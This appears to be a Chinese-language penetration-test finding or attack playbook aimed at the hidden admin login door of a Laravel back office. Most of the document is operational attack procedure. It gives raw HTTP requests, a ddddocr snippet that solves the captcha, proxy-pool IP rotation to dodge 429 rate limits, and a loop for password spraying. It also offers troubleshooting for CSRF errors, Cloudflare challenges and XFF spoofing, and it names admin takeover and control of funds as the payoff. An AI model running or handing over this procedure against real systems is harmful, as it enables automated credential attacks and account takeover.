# 隐藏登录门：captcha 可 OCR + IP 频控可轮换绕过（后台口令可无限脚本化尝试）

## 前置条件
- 目标为 Laravel 后台管理控制中心，登录门路径已拿到（如 `/admin/door-<随机>/login`；可通过未鉴权后台控制器壳路由 `/admin/index` 回显获得）。
- 目标可达（可能经 Cloudflare），工作机具备：
 - `ddddocr`（脚本化 OCR，`pip install ddddocr`）
 - 多出口 IP（代理池 / proxy_pool，绕过按出口 IP 计的频控）
- 无需任何凭据。

## 复现步骤

### 1) 取登录页、csrf _token 与 captcha 图地址
```
GET /admin/door-<随机串>/login HTTP/2
Host: <TARGET>
User-Agent: <浏览器 UA>
```
页面含：
- `<input name="_token" value=...>` 或 `<meta name="csrf-token" content=...>`
- captcha 图：`src=https://<TARGET>/captcha/flat?<rand>`
- 表单字段：`name` / `password` / `captcha`(图形码) / `code`(谷歌验证码)

用同一 Cookie jar 保存会话。

### 2) OCR 识别图形验证码
```
GET /captcha/flat?<rand> # 携带上一步 session cookie，保存为 PNG（实测 160x46）
```
```python
import ddddocr
ocr = ddddocr.DdddOcr(show_ad=False)
cap = ocr.classification(open('cap.png','rb').read) # e.g. '0140'
```

### 3) POST 登录：提交 OCR 出的 captcha
```
POST /admin/door-<随机串>/login HTTP/2
Host: <TARGET>
X-CSRF-TOKEN: <_token>
X-Requested-With: XMLHttpRequest
Content-Type: application/json

{"name":"admin","password":"<候选口令>","captcha":"0140","code":"123456"}
```
判据：
- 回 `{"status":"error","code":422,"message":"用户名或密码错误"}` → **未报“验证码错误”，说明 captcha 关已通过**，请求已进入口令校验（这正是我们要的：验证码防凭据强度验证失效）。
- 若回「验证码错误」→ 本次 OCR 错，重取图重试；OCR 命中率很高，1~2 次即过。
- 口令正确且无 2FA → 返回成功（跳转/下发会话）；有 2FA 才会进入 `code` 校验。

### 4) 频控绕过（按出口 IP 轮换）
- 同一出口 IP 第 2~3 次 POST → `HTTP 429`「请勿频进行繁点击操作」。
- 调用代理池 rotate 换出口 IP（实测 203.0.113.180 → 203.0.113.181），再 POST → 立即恢复 `422`「用户名或密码错误」，429 消失。
- 因此频控只按出口 IP 计，轮换代理即可无限次尝试。

### 5) 组合成口令喷洒闭环（每轮）
```
for password in dict:
 rotate_proxy # 每次换出口 IP，规避 429
 GET /admin/door-.../login # 刷新 _token + captcha 图
 cap = ddddocr.classification(img) # OCR
 POST /admin/door-.../login {...cap...password...}
 if resp 非 422 且非“用户名或密码错误”且非“验证码错误”: HIT
```

## 判据汇总
| 现象 | 含义 |
|-|-|
| 422「用户名或密码错误」 | captcha 已过，口令错（说明 captcha 防御失效，可继续喷洒）|
| 「验证码错误」 | 本次 OCR 错，重取图重试 |
| 400/其它校验错误(code 字段) | 口令对了，进 2FA，需处理 code |
| 429「请勿频进行繁点击操作」 | 当前出口 IP 被频控，换 IP 继续 |

## 常见失败原因
- 一直「验证码错误」：ddddocr 未装/模型不对；图未按会话取（captcha 与 session 绑定，必须同一 Cookie jar）；图端点需带 Cookie。
- 一直 419/CSRF mismatch：_token 或会话过期，需每轮 GET 刷新 _token 并按同一 jar 提交。
- 一直 429 换 IP 无效：目标按 X-Forwarded-For / 真实源 IP 计键（本目标按出口 IP，换出口即生效）；此时需换真出口 IP 或伪造 XFF（参见同类条目按 XFF 计键的绕过）。
- 被 Cloudflare 挑战：补桌面 UA、`Accept: application/json`、Referer，或换出口。
- 拿到 422 就以为失败：不要把 422 当 captcha 失败——422「用户名或密码错误」是 captcha **已过**的正信号，是继续喷洒的依据。

## 价值
- 两层防御（captcha + IP 频控）叠加仍可被全自动化绕过，管理员口令可被无限次脚本化尝试。
- 2FA 仅在口令正确后才校验：若管理员未设 2FA，口令命中即直接进后台，进而可操作资金/后台配置。
